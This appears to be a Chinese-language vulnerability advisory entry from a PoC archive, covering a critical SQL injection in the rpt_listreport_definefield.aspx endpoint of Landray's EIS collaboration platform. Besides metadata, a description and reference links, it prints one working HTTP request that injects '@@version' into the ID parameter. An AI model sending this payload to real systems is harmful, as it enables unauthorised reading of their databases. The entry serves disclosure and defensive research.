---
title: 蓝凌EIS智慧协同平台 /SM/rpt_listreport_definefield.aspx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2024-12-13'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/gnexofc3TO4TuriTzoFwVKj0h6qx5cKUXuCrLYI6goyTvH92xWXo3FysMG675xkCxGxK2sYhVQBwxsOdeU0lur3WAGu632xAFdQ7jpzmrcPSNP4i0a08AJYQlGWpCQjXASW77K-Vfx6qnpk
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0rpt_listreport_definefield.aspx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/nnn2188185/article/details/136441056
- https://cn-sec.com/archives/2544293.html
- https://cn-sec.com/archives/2541145.html
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0rpt_listreport_definefield.aspx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6327.html
---

# 蓝凌EIS智慧协同平台 /SM/rpt_listreport_definefield.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gnexofc3TO4TuriTzoFwVKj0h6qx5cKUXuCrLYI6goyTvH92xWXo3FysMG675xkCxGxK2sYhVQBwxsOdeU0lur3WAGu632xAFdQ7jpzmrcPSNP4i0a08AJYQlGWpCQjXASW77K-Vfx6qnpk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2024-12-13
- **PoC 状态**：Public

## 描述

蓝凌EIS智慧协同平台是一款专为企业提供高效协同办公和团队合作的产品。该漏洞存在于 rpt_listreport_definefield.aspx 接口处，由于未对用户输入的SQL语句进行过滤或验证，攻击者可以通过构造恶意请求，利用此漏洞获取数据库敏感信息。

## PoC

```http
GET /SM/rpt_listreport_definefield.aspx?ID=2%20and%201=@@version--+ HTTP/1.1
```

独立文件：[`pocs/2024/2024_蓝凌eis智慧协同平台-sm-rpt-listreport-definefield-aspx-sql-注入漏洞.http`](../../pocs/2024/2024_蓝凌eis智慧协同平台-sm-rpt-listreport-definefield-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0rpt_listreport_definefield.aspx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/nnn2188185/article/details/136441056
- https://cn-sec.com/archives/2544293.html
- https://cn-sec.com/archives/2541145.html
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0rpt_listreport_definefield.aspx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6327.html
